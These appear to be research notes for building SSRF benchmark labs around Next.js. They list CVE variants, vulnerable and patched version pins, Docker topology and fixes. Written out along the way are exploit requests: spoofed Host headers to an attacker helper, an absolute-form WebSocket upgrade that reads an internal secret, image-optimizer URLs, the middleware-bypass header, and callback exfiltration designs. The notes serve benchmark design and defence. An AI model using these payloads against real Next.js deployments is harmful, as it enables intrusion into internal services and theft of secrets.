# SSRF variants in current Next.js (App Router / RSC) for Webench

Research notes, 2026-12-06. Question: which realistic SSRF variants exist in current Next.js apps, which ones reproduce in Docker Compose with pinned Next.js versions, how a full-read or blind variant reaches the **Run secret** held by an internal-only service, and what the **Twin** changes.

## How to read this

Evidence tags used on each claim:

- **[adv]**: stated in the GitHub security advisory (GHSA) or the vendor changelog.
- **[src]**: read in Next.js source at the named git tag, or in the fix commit diff.
- **[test]**: shown by a regression test that Vercel added with the fix.
- **[doc]**: stated in the current Next.js docs (nextjs.org, last updated 2026-12).
- **[research]**: stated in a third-party researcher write-up. These are secondary sources, so each one is cross-checked against source where possible.
- **[recon]**: my reconstruction from source. I have not run it.
- **[unverified]**: could not confirm.

**None of the PoCs below were executed.** Nothing here was built or run in Docker. Every "full read" claim comes from reading code paths and upstream tests, not from a live lab.

Version facts (existence, publish dates, `engines`) come from the npm registry (`registry.npmjs.org/next`) as of 2026-12-06. At that date `latest` is 16.5.0, `backport` is 15.5.29 and `next-14` is 14.2.35.

## Summary table

| # | Variant | Bug lives in | Vulnerable pin | Twin change | Read type | Attacker-run server needed? |
|---|---|---|---|---|---|---|
| A | Server Action `redirect()` + spoofed `Host` (CVE-2024-34351) | Next.js | **14.1.0** (`next start`) | **14.1.1** | Full | Yes (HEAD/GET redirector) |
| B | Server Action redirect on a **custom server**, `Host`/`X-Forwarded-Host` (CVE-2026-64649) | Next.js | **15.5.20** (custom `server.js`) | **15.5.21**, or set `__NEXT_PRIVATE_ORIGIN` | Blind; full only if the target answers `text/x-component` | Optional |
| C | Middleware reflects request headers via `NextResponse.next({ headers })`, then a `Location:` header is proxied (CVE-2025-57822) | Next.js + app misuse | **14.2.31** | **14.2.32** and/or `NextResponse.next({ request: { headers } })` | Full | No |
| D | WebSocket upgrade with an absolute-form request target (CVE-2026-44578) | Next.js, zero app code | **15.5.15** (`next start`) | **15.5.16** | Full | No |
| E | `rewrites()` destination hostname built from a param (CVE-2026-64645) | Next.js + config | **15.5.20** | **15.5.21** and a `[a-z0-9-]+` capture | Full | No |
| F | `/_next/image` optimizer with permissive `remotePatterns` | Config (+ version-specific leaks) | **14.2.30** (Content-Type fallback) or any ≤15.5.x with `dangerouslyAllowSVG` (XML/SVG sniff) | Narrow `remotePatterns`; ≥14.2.31/15.4.5 drops the header fallback; 16.x blocks private IPs | Full for image/XML-looking bodies, blind otherwise | Only for the redirect sub-variant |
| F4 | Image optimizer DNS rebinding past the private-IP check (CVE-2026-94483) | Next.js | **16.3.7** | **16.3.8** | As F | Custom DNS server |
| G | Server-side `fetch()` of a user-influenced URL in RSC / route handler / Server Action | App code | Any (pin a fully patched version) | Allowlist + DNS pinning + private-range block + no redirects | Full or blind by design | Optional |
| H | Middleware `NextResponse.rewrite()` to a user-controlled URL, or a `next.config` rewrite whose whole host is a param | App code | Any | Map input to an allowlist | Full | No |

Recommended set for a first batch: **A, C, D, G-full, G-blind**. Each has a clear root cause, a clean Twin and a deterministic oracle. B, E and F4 work but are fiddlier; see their notes.

## Shared lab topology

```
attacker ──(edge net)──► app (Next.js) ──(internal net, internal: true)──► secret-svc
                    ▲
                    └── attacker's helper/OOB server (must be reachable FROM app for A, F-redirect, G-blind)
```

- `secret-svc` sits only on an `internal: true` network, so the attacker cannot route to it. `app` is on both networks.
- Expose Next.js **directly** (no nginx in front) for A, B, C and D. A reverse proxy that pins `Host` defeats A and B. One that normalizes the request target to origin-form defeats D. The advisories call out both mitigations: [GHSA-fr5h-rqp8-mj6g](https://github.com/vercel/next.js/security/advisories/GHSA-fr5h-rqp8-mj6g), [GHSA-89xv-2m56-2m9x](https://github.com/vercel/next.js/security/advisories/GHSA-89xv-2m56-2m9x), [GHSA-c4j6-fc7j-m34r](https://github.com/vercel/next.js/security/advisories/GHSA-c4j6-fc7j-m34r).
- Node base image: 14.x needs `>=18.17.0`, 15.x needs `^18.18.0 || ^19.8.0 || >=20.0.0`, 16.x needs `>=20.9.0` (npm `engines`).
- Several variants (A, F-redirect, G-blind) need the app to make **outbound** requests to a host the attacker controls. In Webench terms that host is the Harness's out-of-band collector, so the Challenge's network must let `app` reach it. That is a topology decision for the Challenge.
- All Docker bridge addresses are private (RFC 1918). That matters for variant F on Next 16, whose image optimizer refuses private IPs by default [doc][src].

---

## A. Server Actions `redirect()` + spoofed `Host`: CVE-2024-34351

**Primary sources:** [GHSA-fr5h-rqp8-mj6g](https://github.com/vercel/next.js/security/advisories/GHSA-fr5h-rqp8-mj6g) (affected `>=13.4.0 <14.1.1`, fixed 14.1.1). Fix: [PR #62561](https://github.com/vercel/next.js/pull/62561) / [commit 8f7a6ca](https://github.com/vercel/next.js/commit/8f7a6ca7d21a97bc9f7a1bbe10427b5ad74b9085). Original research: Adam Kues and Shubham Shah (Assetnote, now Searchlight Cyber), [Digging for SSRF in NextJS apps](https://www.slcyber.io/research/digging-for-ssrf-in-nextjs-apps), 2024-05-09.

**Preconditions** [adv]: self-hosted, uses Server Actions, and the action calls `redirect()` to a path starting with `/`.

**Mechanism** [src, `packages/next/src/server/app-render/action-handler.ts` @ v14.1.0]:
- `createRedirectRenderResult` builds `fetchUrl = new URL(\`${proto}://${req.headers['host']}${basePath}${redirectUrl}\`)`. The host is the raw client `Host` header.
- `proto` comes from `initURL` (base-server). On plain-HTTP `next start` it is `http` [src, base-server.ts @ v14.1.0].
- It sends `HEAD fetchUrl`. If the response has `content-type === 'text/x-component'`, it sends `GET fetchUrl`, copies the response headers and **streams the body back to the client** (`new FlightRenderResult(response.body)`).
- `fetch` follows redirects by default, so the GET can bounce anywhere.

**CSRF gate:** the action handler compares `Origin` with `Host`/`X-Forwarded-Host`. When `Origin` is **absent** it only logs a warning and continues [src, v14.1.0 and v15.5.20]. So the attacker just omits `Origin`.

**Full-read exploit** [research, matches src]:
1. Get the action ID from a client chunk (`createServerReference("<id>", ...)`), and find an action that ends in `redirect('/...')`.
2. Send `POST /any-path` with `Next-Action: <id>`, `Host: attacker-helper:8000`, no `Origin`, and a minimal body.
3. The helper answers `HEAD` with `200` and `Content-Type: text/x-component`. It answers `GET` with `302 Location: http://secret-svc:8080/secret`.
4. Next.js follows the 302 and streams the internal body back in the action response, which contains the Run secret.

The Searchlight PoC is a Flask catch-all route that does exactly this.

**Blind variant:** if the helper does not return `text/x-component` on HEAD, no GET follows. The attacker only sees an inbound `HEAD /<redirect path>` with an `x-action-redirect` header [research]. That is detection-only, not exfiltration.

**Twin:** Next **14.1.1**. `start-server.ts` sets `process.env.__NEXT_PRIVATE_HOST = \`${actualHostname}:${port}\`` and the action handler uses that instead of the request header [src, commit 8f7a6ca]. This only protects `next start` and standalone output. Custom servers stayed vulnerable; see B.

**Lab notes:**
- 14.1.0 predates React2Shell (CVE-2025-55182 hits `>=14.3.0-canary.77`, 15.x and 16.x [adv GHSA-9qr9-h5gf-34mp]), so that unintended RCE path is absent.
- 14.1.0 *is* in range of CVE-2025-29927 (middleware auth bypass, fixed 14.2.25 [adv GHSA-f82v-jwr5-mffw]). Keep authorization out of middleware-only checks in this Product.
- In 14.x, `GET` fetches in Server Components are cached by default and Next 15 changed that [Next.js 15 blog](https://nextjs.org/blog/next-15). This does not affect the action path, which sets `fetchCache = 'default-no-store'` [src].

## B. Server Actions on custom servers: CVE-2026-64649

**Primary sources:** [GHSA-89xv-2m56-2m9x](https://github.com/vercel/next.js/security/advisories/GHSA-89xv-2m56-2m9x) (affected `>=14.1.1 <15.5.21`, `>=16.0.0 <16.2.11`; credit oxqnd). Fix commits: [e3e5666 (15.x)](https://github.com/vercel/next.js/commit/e3e5666ccead3a15162793d697af5e48b7cc0498), [b512063 (16.x)](https://github.com/vercel/next.js/commit/b51206321854193208c0805ba42acc49287f942b).

**Preconditions** [adv]: Server Actions, and an incoming host header that is not pinned. In practice that means a **custom server** (`next()` + `http.createServer`). "`next start` and standalone output do the same [pin the host] from version 14.2 onward." No 14.x fix exists. The 14.x workaround is to pin `Host`/`X-Forwarded-Host` upstream or set `__NEXT_PRIVATE_ORIGIN` (≥14.2.0) [adv].

**Mechanism** [src, action-handler.ts @ v15.5.20]:
- The origin is `process.env.__NEXT_PRIVATE_ORIGIN || \`${proto}://${originalHost.value}\``. `parseHostHeader` prefers `X-Forwarded-Host`, then `Host`.
- Since 14.2 there is **no HEAD preflight** (checked at v14.2.35 and v15.0.0–15.5.20). The handler does one `GET` with the `RSC: 1` header and default redirect-following. It streams the body **only if the final response's `content-type` starts with `text/x-component`**; otherwise it cancels the body and returns empty.
- The forwarded-action path (`createForwardedActionResponse`) does the same with a `POST`, `redirect: 'manual'` [src].

**Read type:**
- Blind by default: the attacker's helper sees the request; the internal body is discarded.
- **Full read [recon]:** make the target an internal service that itself answers `text/x-component`, for example an internal-only Next.js admin app. The forwarded `RSC: 1` header makes it return its Flight payload, which renders the secret. Either point `X-Forwarded-Host` straight at it (the path is the app's redirect path), or bounce through the helper to choose any path.
- The advisory also says "in some configurations, it's also possible to obtain internal values that weaken middleware/proxy authorization". The exact values are not published [unverified]. CVE-2025-30218 (`x-middleware-subrequest-id` leaking to external hosts) [adv GHSA-223j-4rm8-mrmf] is a plausible relative.

**Twin:** **15.5.21**. It derives the origin from `initURL` (the server's configured hostname/port) and never from request headers, and throws if that is unavailable [src, e3e5666]. Alternatively keep the version and set `__NEXT_PRIVATE_ORIGIN`.

**Lab notes:**
- 15.5.20 is after the React2Shell fix (15.5.7), but it is in range of image-optimizer RCEs (GHSA-2xp9-vwfh-vxw4 AVIF `<15.5.24`, GHSA-2464-fhr4-w9xw SVG `<=15.5.27`). Set `images: { unoptimized: true }` in this Product.
- It is also in range of E, so do not ship host-templated rewrites here.

## C. Middleware reflects request headers, then `Location` is proxied: CVE-2025-57822

**Primary sources:** [GHSA-4342-x723-ch2f](https://github.com/vercel/next.js/security/advisories/GHSA-4342-x723-ch2f) (fixed 14.2.32 and 15.4.7). [Vercel changelog](https://vercel.com/changelog/cve-2025-57822) (credits Dominik Prodinger / RootSys, Nicolas Lamoureux / Latacora). Fix: [commit 9c9aaed (#82588)](https://github.com/vercel/next.js/commit/9c9aaed5bb9338ef31b0517ccf0ab4414f2093d8). Secondary: [Intigriti CTF 0825 write-up](https://www.intigriti.com/researchers/blog/hacking-tools/catflix-ctf-ssrf-nextjs-middleware), [Intigriti, Hunting for SSRF in Next.js targets](https://www.intigriti.com/researchers/blog/hacking-tools/ssrf-vulnerabilities-in-nextjs-targets).

**Vulnerable app code:** the misuse the docs warn against [doc, [NextResponse.next](https://nextjs.org/docs/app/api-reference/functions/next-response)]:

```ts
// middleware.ts  (vulnerable Product)
export function middleware(req: NextRequest) {
  const h = new Headers(req.headers); h.set('x-tenant', 't1')
  return NextResponse.next({ headers: h })   // response headers = attacker's request headers
}
```

**Mechanism** [src, `router-utils/resolve-routes.ts` + `router-server.ts` @ v14.2.31 / v15.4.6]:
- Middleware response headers are interpreted by the router. Incoming `x-middleware-rewrite` and similar are stripped by `filterInternalHeaders` [src, `server-ipc/utils.ts` @ v14.2.31], but **`location` is not**.
- When `middlewareHeaders['location']` is set, the old code relativizes it against `initUrl`. For a different origin it stays absolute. It sets `parsedUrl` from it and returns `finished: true` with the middleware's status (200).
- `router-server` then hits `if (finished && parsedUrl.protocol) return proxyRequest(...)`. That is an http-proxy pass to the attacker-chosen URL, with the response streamed back. **Full read.**

**Exploit** [recon, consistent with the fix's regression test]: `GET / HTTP/1.1` + `Location: http://secret-svc:8080/secret`. The response body is the internal response.

**Twin:**
- **14.2.32** treats `Location` as a redirect only when the status is a redirect code; otherwise it passes it through as a plain header [src, 9c9aaed].
- Better: also fix the app code to `NextResponse.next({ request: { headers } })`, the documented form.
- On 14.2.32 with the bad code still in place, the attacker's headers are still reflected into the response. That is not SSRF, but a Twin with any reflection is untidy.

**Pin choice:** prefer **14.2.31** over 15.4.6. 15.4.6 is in React2Shell range (fixed 15.4.8) [adv GHSA-9qr9-h5gf-34mp]. 14.2.31 is not, and it already has the image Content-Type fix (so variant F1 does not leak through it).

## D. WebSocket upgrade with absolute-form request target: CVE-2026-44578

**Primary sources:** [GHSA-c4j6-fc7j-m34r](https://github.com/vercel/next.js/security/advisories/GHSA-c4j6-fc7j-m34r) (affected `>=13.4.13 <15.5.16`, `>=16.0.0 <16.2.5`). Fix: [commit c4f6908 "router-server: guard upgrade proxy against absolute-url SSRF"](https://github.com/vercel/next.js/commit/c4f69086cc), including test `test/e2e/rewrite-request-smuggling/rewrite-request-smuggling.test.ts`. Secondary: [SonicWall write-up](https://www.sonicwall.com/blog/next-js-websocket-upgrade-handler-ssrf).

**Preconditions** [adv]: self-hosted on the built-in Node.js server. No app code, middleware or rewrites are needed [test: the regression test uses a bare app].

**Mechanism** [src, router-server.ts @ v15.4.6]:
- `resolveRoutes` starts with `parsedUrl = url.parse(req.url)`. For an absolute-form request line (`GET http://host:port/path HTTP/1.1`), `parsedUrl.protocol` is already set.
- The upgrade handler did `if (matchedOutput) socket.end(); if (parsedUrl.protocol) return proxyRequest(req, socket, parsedUrl, head)`. It had no `finished`/status check, so the request was proxied to the absolute URL.
- http-proxy 1.18.1's WS pass writes a non-101 upstream response straight back to the client socket (`if (!res.upgrade) { socket.write(createHttpHeader(...)); res.pipe(socket) }`) [src, `lib/http-proxy/passes/ws-incoming.js`]. **So an ordinary HTTP internal service is read in full.**

**Exploit** [test, verbatim shape]:

```
GET http://secret-svc:8080/secret HTTP/1.1
Host: app:3000
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
```

The fixed version's test asserts the backend body is **not** returned, which implies the vulnerable one returns it. Send the request over a raw socket: SonicWall notes curl normalizes absolute-form targets. `curl --request-target` may work [unverified]. The internal path must not match an app route, because `matchedOutput` ends the socket [src].

**Twin:** **15.5.16**. It proxies an upgrade only when `finished && parsedUrl.protocol && !statusCode`, meaning routing explicitly produced an external rewrite [src, c4f6908].

**Pin choice:** **15.5.15** (2026-04-08). It is after the React2Shell fix, but in image-RCE range, so set `images.unoptimized: true`. 14.2.35 is also vulnerable (range starts 13.4.13) but has no fixed 14.x Twin.

## E. `rewrites()` destination hostname from a param: CVE-2026-64645

**Primary sources:** [GHSA-p9j2-gv94-2wf4](https://github.com/vercel/next.js/security/advisories/GHSA-p9j2-gv94-2wf4) (affected `>=12.0.0 <15.5.21`, `>=16.0.0 <16.2.11`; credit KalliopeMain). Fix commits: [35f5013 (15.x)](https://github.com/vercel/next.js/commit/35f501357e9b0fe7c950b0d6aa8fcf5343f707e9), [d303326 (16.x)](https://github.com/vercel/next.js/commit/d3033266c6dff23f7be71e19341fe3a8c6e2c599).

**Vulnerable config** [adv, verbatim pattern]: `destination: 'https://:tenant.api.example.com'` (path param), or `has: [{ type: 'query', key: 'region', value: '(?<region>.+)' }]` + `destination: 'https://:region.api.example.com'`. The advisory says it "can be pointed at an arbitrary hostname, regardless of the rule's hostname suffix". The rewrite proxies and serves the response from the app's origin, so it is a **full read**.

**Mechanism** [src, fix diff]:
- `prepareDestination` compiled the hostname template with `{ validate: false }` and **no encoding**. The fix adds `encode: encodeURIComponent`.
- The proxy target went to the vendored http-proxy, which parsed it with legacy `url.parse`. The fix replaces that with a WHATWG-based parser and adds `new URL(target)` validation in `proxy-request.ts`.

**Exploit payload [recon, not published, verify empirically]:** with the `has` query variant, `?region=secret-svc:8080/secret%23` yields hostname text `secret-svc:8080/secret#.api.example.com`. Legacy `url.parse` ends the host at `/` (or `#`, `?`, `;`, ...), so the effective target is `secret-svc:8080` with path `/secret`. The advisory's own workaround (constrain the capture to `[a-z0-9-]+`) implies host-terminating characters are the vector. The [SecureLayer7 write-up](https://securelayer7.net/lab/cve-2026-64645-nextjs-ssrf-rewrite-destination-hostname) shows `GET /169.254.169.254` producing `169.254.169.254.api.example.com`. That does not obviously escape the suffix, so treat it as unreliable [research, doubtful].

**Twin:** **15.5.21**, plus a hostname-safe capture regex.
- Caution: even on patched versions, a rule whose **entire host** is a param (`http://:host/...`) is still an app-code SSRF to any default-port internal host (see H). Keep a fixed suffix in the Twin.
- 15.5.20 is also vulnerable to B, so keep Server Actions redirect-free in this Product, or use a non-custom server (B needs a custom server).

## F. `/_next/image` optimizer

**Primary sources:**
- Docs: [Image component reference](https://nextjs.org/docs/app/api-reference/components/image), sections `remotePatterns`, `maximumRedirects`, `dangerouslyAllowLocalIP`, `dangerouslyAllowSVG`, and the version history.
- Source: `packages/next/src/server/image-optimizer.ts` at v14.1.0, v14.2.30/31, v15.4.4/5, v15.5.20, v16.0.0 and v16.3.7.
- Research: [Searchlight, Digging for SSRF](https://www.slcyber.io/research/digging-for-ssrf-in-nextjs-apps).

**Base condition:** `images.remotePatterns` with `hostname: '**'` (and `protocol: 'http'`), or an allowlisted host with an open redirect. Omitting `protocol`/`port`/`pathname`/`search` implies `**` [doc].

**Version-specific behaviour** [src unless noted]:

| Behaviour | ≤14.2.30, ≤15.4.4 | 14.2.31+, 15.4.5–15.5.x | 16.0.0+ |
|---|---|---|---|
| Private-IP block | none | none | **on by default** (`dangerouslyAllowLocalIP: false`, added 16.0.0 [doc]); re-checked per redirect hop |
| Redirects | fetch default (follow) | fetch default (follow) | manual, max 3 (`maximumRedirects`, added 16.0.0 [doc]); `remotePatterns` **not** re-checked on hops [doc] |
| Upstream type | magic bytes, **else upstream `Content-Type` header** | magic bytes only (CVE-2025-55173 fix, [GHSA-xv57-4mr9-wg8v](https://github.com/vercel/next.js/security/advisories/GHSA-xv57-4mr9-wg8v)) | magic bytes only |
| If sharp fails | returns **raw upstream bytes** with `upstreamType` | same, but `upstreamType` must come from magic bytes | same |
| SVG (`<?xml` prefix; also `<svg` in 15.5) | returned raw if `dangerouslyAllowSVG` | same | same |

**F1 full read: Content-Type fallback (pin 14.2.30) [src, recon]**
- The internal response declares `Content-Type: image/png` (or any non-SVG `image/*`) but has a text body. sharp fails, and the catch returns `{ buffer: upstreamBuffer, contentType: upstreamType }`, so the raw secret comes back.
- Request: `/_next/image?url=http://secret-svc:8080/secret&w=64&q=75`. `w` must be in `deviceSizes`/`imageSizes`.
- This needs an internal service that mislabels its responses, for example an internal asset/thumbnail store. That is a plausible but deliberate Product design choice.
- Twin: **14.2.31** (no header fallback), and/or a narrow `remotePatterns`.

**F2 full read: XML/SVG sniff (any ≤15.5.x, or 16.x with `dangerouslyAllowLocalIP: true`) [src, research]**
- With `dangerouslyAllowSVG: true`, any internal body starting with `<?xml` (or `<svg` on 15.5) is detected as SVG and returned raw.
- Realistic targets: S3-compatible storage (MinIO-style XML listings and errors) or a legacy XML config/SOAP service.
- Twin: `dangerouslyAllowSVG: false` plus narrow `remotePatterns`. On 16.x also leave `dangerouslyAllowLocalIP` false.

**F3 open redirect on an allowlisted host:** works on ≤15.x as-is. On 16.x the private-IP check per hop blocks it unless `dangerouslyAllowLocalIP: true`. The docs justify that setting for "a VPC with split-horizon DNS", a realistic excuse for the Vulnerable target [doc].

**F4 DNS rebinding: CVE-2026-94483** ([GHSA-cjq9-62q9-8jv4](https://github.com/vercel/next.js/security/advisories/GHSA-cjq9-62q9-8jv4), affected `>=16.0.0 <16.3.8`):
- 16.0.0–16.3.7 resolve the hostname once for the private-IP check, then let `fetch` resolve it again.
- Fix [commit e002ad6](https://github.com/vercel/next.js/commit/e002ad68bd676bb0ed0c87bb22e3590304763e0b) pins the socket to the checked addresses (`createPinnedLookup`) [src].
- Lab: a custom DNS container on the app's `dns:` setting. It answers a non-private IP first and `secret-svc`'s IP second, for a hostname inside `remotePatterns`. Twin: **16.3.8**. Only a few lines of config, but more moving parts than other variants.

**Blind variant (all versions):** the optimizer propagates the upstream status (`ImageError(res.status, ...)`), returns 400 "isn't a valid image" for 200 non-image bodies, and 504 after a 7 s timeout [src]. That gives a host/port/path oracle. Pulling a Run secret through it needs an internal oracle endpoint (see "Blind exfiltration designs").

**Unintended-path hazard:** image optimization on ≤15.5.27 / ≤16.4.0 is in range of the sharp/libheif RCE advisories (GHSA-2xp9-vwfh-vxw4 AVIF, GHSA-2464-fhr4-w9xw SVG on glibc). GHSA-2464 says fresh installs get a fixed `sharp` (≥0.35.5). **Pin a fixed `sharp` via the lockfile/`overrides`** in every Product that keeps the optimizer on.

## G. App-code: server-side `fetch()` with user-influenced URLs (any version)

Nothing Next-specific is broken here. These are the realistic shapes in App Router code. Pin a **fully patched** Next (16.5.0 or 15.5.29 at time of writing) so that no framework bug gives an alternate path.

- **G1 full read: link preview / import from URL.**
  - A route handler (`app/api/preview/route.ts`) or Server Action runs `fetch(url)` on a user URL and returns the body or the parsed `<title>`/OG tags.
  - Partial read (title only) is realistic and still yields the secret if `secret-svc` puts it in `<title>`.
- **G2 full read: Host-derived self-fetch [recon].**
  - Node `fetch` needs absolute URLs, so RSC code often builds `${proto}://${headers().get('x-forwarded-host') ?? headers().get('host')}` and fetches its own `/api/...`, then renders the JSON.
  - The attacker sets `X-Forwarded-Host: attacker-helper`. The helper 302s to `http://secret-svc:8080/secret` (fetch follows redirects), and the page renders the result.
  - This is a Next-idiomatic sibling of A that works on any version.
- **G3 blind: webhook tester.** A Server Action runs `fetch(url, { method: 'POST' })` and returns only "delivered / failed".
- **Caching gotcha:** on Next 14, `GET` fetches in Server Components are cached by default. Next 15 made fetches and GET route handlers uncached by default [[Next.js 15 blog](https://nextjs.org/blog/next-15)]. On 14.x pins use `cache: 'no-store'`, or a cached response could outlive a Run secret rotation inside one container lifetime.
- **Twin:**
  - Fixed allowlist of schemes and hosts.
  - Resolve once, reject private, loopback and link-local addresses, and **connect to the checked address**.
  - `redirect: 'manual'` or `'error'`.
  - For G2, build self-URLs from config, not request headers.
  - Next 16.3.8's `createPinnedLookup` in `image-optimizer.ts` is a ready reference implementation of the pinning step [src, e002ad6].

## H. App-code: rewrite to a user-controlled destination (any version)

- `NextResponse.rewrite()` "rewrites (proxies) the given URL" [doc, [NextResponse](https://nextjs.org/docs/app/api-reference/functions/next-response)]. External destinations are proxied by `router-server` through `proxyRequest` [src].
- So middleware/proxy code like `NextResponse.rewrite(new URL(req.nextUrl.searchParams.get('origin')!))`, or a tenant host taken from a cookie or header, is a full-read SSRF.
- Same for `next.config` rewrites that put the **whole host** in a param. The CVE-2026-64645 fix encodes `:` and `/` but does not stop a bare hostname, so a default-port internal service is still reachable [recon from fix diff].
- Docs: external rewrites are a supported feature ("Rewriting to an external URL") [doc, [rewrites](https://nextjs.org/docs/app/api-reference/config/next-config-js/rewrites)]. Next 16 renamed `middleware` to `proxy` [doc, [proxy.js](https://nextjs.org/docs/app/api-reference/file-conventions/proxy)].
- Twin: map the input to an allowlisted set of origins (`{ eu: 'http://eu-api', us: 'http://us-api' }[region]`) and 404 otherwise.

## Related advisories that are not SSRF primitives on their own

- **CVE-2025-29927** middleware authorization bypass via `x-middleware-subrequest` (fixed 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3) [adv GHSA-f82v-jwr5-mffw]. Payload per version family is in [zhero & inzo_, "Next.js and the corrupt middleware"](https://zhero-web-sec.github.io/research-and-things/nextjs-and-the-corrupt-middleware), e.g. `middleware:middleware:middleware:middleware:middleware`. It is useful as a **chain** ("SSRF endpoint gated only by middleware auth"), and a hazard in any pin below those versions.
- **CVE-2026-29057** request smuggling through external rewrites (chunked `DELETE`/`OPTIONS`; fixed 15.5.13 / 16.1.7) [adv GHSA-ggv3-7p47-pfv8]. It reaches other paths on the rewrite backend, not arbitrary hosts.
- **CVE-2026-119348** response desync when route handlers forward fetched responses unchanged behind an HTTP/1.1 pipelining proxy (fixed 15.5.29 / 16.4.5) [adv GHSA-pc58-hwjq-p385]. Relevant if a G1 Product returns `fetch()` responses verbatim behind a proxy.
- **CVE-2025-30218** `x-middleware-subrequest-id` leaked to external hosts by middleware `fetch` [adv GHSA-223j-4rm8-mrmf].

## Unintended-path checklist for every pin

1. **React2Shell CVE-2025-55182** (RSC RCE): each 15.x line is fixed separately (15.0.5, 15.1.9, 15.2.6, 15.3.6, 15.4.8, 15.5.7), plus 16.0.7. So avoid 15.0.0–15.0.4, 15.1.0–15.1.8, 15.2.0–15.2.5, 15.3.0–15.3.5, 15.4.0–15.4.7, 15.5.0–15.5.6, 16.0.0–16.0.6 and 14.3 canaries from 14.3.0-canary.77 on [adv GHSA-9qr9-h5gf-34mp]. RCE on `app` would reach `secret-svc` directly and skip the intended bug.
2. **Image optimizer RCEs**: `images.unoptimized: true` unless the variant needs the optimizer; otherwise pin a fixed `sharp`.
3. **Other 2026 RCEs**: `next/og` ImageResponse (16.2.0–16.3.5) [adv GHSA-vcvr-r3jv-pc5j] and `use cache` typed arrays (16.0.0–16.4.0) [adv GHSA-673q-mjm6-r5xr]. Avoid those features on 16.x pins.
4. **Middleware bypass** (pins below 14.2.25 / 15.2.3): do not let middleware be the only gate.
5. A pin chosen for one framework bug can be in range of another SSRF bug (15.5.20 has both B and E). Check the full advisory list for the chosen version: `gh api repos/vercel/next.js/security-advisories`.

## Blind exfiltration designs (for G3, F-blind, B-blind)

A blind SSRF only proves impact under the Oracle if the internal service offers a second channel. Options, from most to least realistic:

1. **Callback endpoint on the internal service.** For example an internal job runner or report service with `GET /export?notify=<url>` that POSTs the Run secret to `notify`. The attacker points it at their OOB collector. This needs `secret-svc` → collector egress.
2. **Boolean oracle.** For example an internal `GET /v1/keys/check?prefix=` that returns 200/404, read through the optimizer's status propagation (F) or the webhook tester's delivered/failed (G3). It is deterministic, but char-by-char extraction is slow and looks contrived.
3. Timing: avoid, not deterministic.

## Open questions and items I could not verify

- Exact CVE-2026-64645 escape payloads (E). Reconstructed from the fix diff only.
- Whether `curl --request-target` reproduces D, or whether a raw socket is needed.
- The "internal values that weaken middleware/proxy authorization" in CVE-2026-64649 (B).
- Searchlight's claim that a missing upstream `Content-Type` leaks the full body via `/_next/image`. In v14.1.0 source, a body with no magic bytes and no header gives `upstreamType` null, sharp fails, and the result is a 400. I could not reproduce the claim from source [contradicted by src, unverified in practice].
- B full-read through an internal Next.js app answering `text/x-component` [recon].
- All lab PoCs: none were run.

## Sources

Advisories (all fetched with `gh api repos/vercel/next.js/security-advisories/<id>` and `gh api advisories/<id>`):
- https://github.com/vercel/next.js/security/advisories/GHSA-fr5h-rqp8-mj6g (CVE-2024-34351)
- https://github.com/vercel/next.js/security/advisories/GHSA-89xv-2m56-2m9x (CVE-2026-64649)
- https://github.com/vercel/next.js/security/advisories/GHSA-4342-x723-ch2f (CVE-2025-57822)
- https://github.com/vercel/next.js/security/advisories/GHSA-c4j6-fc7j-m34r (CVE-2026-44578)
- https://github.com/vercel/next.js/security/advisories/GHSA-p9j2-gv94-2wf4 (CVE-2026-64645)
- https://github.com/vercel/next.js/security/advisories/GHSA-cjq9-62q9-8jv4 (CVE-2026-94483)
- https://github.com/vercel/next.js/security/advisories/GHSA-xv57-4mr9-wg8v (CVE-2025-55173)
- https://github.com/vercel/next.js/security/advisories/GHSA-f82v-jwr5-mffw (CVE-2025-29927)
- https://github.com/vercel/next.js/security/advisories/GHSA-223j-4rm8-mrmf (CVE-2025-30218)
- https://github.com/vercel/next.js/security/advisories/GHSA-ggv3-7p47-pfv8 (CVE-2026-29057)
- https://github.com/vercel/next.js/security/advisories/GHSA-pc58-hwjq-p385 (CVE-2026-119348)
- https://github.com/vercel/next.js/security/advisories/GHSA-9qr9-h5gf-34mp (CVE-2025-55182)
- https://github.com/vercel/next.js/security/advisories/GHSA-2xp9-vwfh-vxw4, GHSA-2464-fhr4-w9xw, GHSA-vcvr-r3jv-pc5j, GHSA-673q-mjm6-r5xr
- https://vercel.com/changelog/cve-2025-57822

Fix commits:
- https://github.com/vercel/next.js/commit/8f7a6ca7d21a97bc9f7a1bbe10427b5ad74b9085
- https://github.com/vercel/next.js/commit/e3e5666ccead3a15162793d697af5e48b7cc0498
- https://github.com/vercel/next.js/commit/b51206321854193208c0805ba42acc49287f942b
- https://github.com/vercel/next.js/commit/9c9aaed5bb9338ef31b0517ccf0ab4414f2093d8
- https://github.com/vercel/next.js/commit/c4f69086cc
- https://github.com/vercel/next.js/commit/35f501357e9b0fe7c950b0d6aa8fcf5343f707e9
- https://github.com/vercel/next.js/commit/d3033266c6dff23f7be71e19341fe3a8c6e2c599
- https://github.com/vercel/next.js/commit/e002ad68bd676bb0ed0c87bb22e3590304763e0b

Source files read at tags: `packages/next/src/server/app-render/action-handler.ts` (v14.1.0, v14.1.1, v14.2.35, v15.0.0–v15.2.0, v15.5.20, v16.2.10); `packages/next/src/server/image-optimizer.ts` (v14.1.0, v14.2.30, v14.2.31, v14.2.32, v15.0.0, v15.4.4, v15.4.5, v15.5.20, v16.0.0, v16.3.7); `packages/next/src/server/lib/router-server.ts` (v15.4.6, v15.5.16); `packages/next/src/server/lib/router-utils/resolve-routes.ts` (v14.2.31, v14.2.32, v15.4.6, v15.5.16); `packages/next/src/server/lib/server-ipc/utils.ts` (v14.2.31, v15.4.6); `packages/next/src/server/base-server.ts` (v14.1.0); http-proxy 1.18.1 `lib/http-proxy/passes/ws-incoming.js` (npm tarball).

Docs:
- https://nextjs.org/docs/app/api-reference/components/image
- https://nextjs.org/docs/app/api-reference/functions/next-response
- https://nextjs.org/docs/app/api-reference/file-conventions/proxy
- https://nextjs.org/docs/app/api-reference/config/next-config-js/rewrites
- https://nextjs.org/blog/next-15

Researcher write-ups:
- https://www.slcyber.io/research/digging-for-ssrf-in-nextjs-apps (Kues and Shah, 2024-05-09; formerly assetnote.io)
- https://zhero-web-sec.github.io/research-and-things/nextjs-and-the-corrupt-middleware (Allam and Allam, 2025-03)
- https://www.intigriti.com/researchers/blog/hacking-tools/ssrf-vulnerabilities-in-nextjs-targets (blackbird-eu, 2025-09-28)
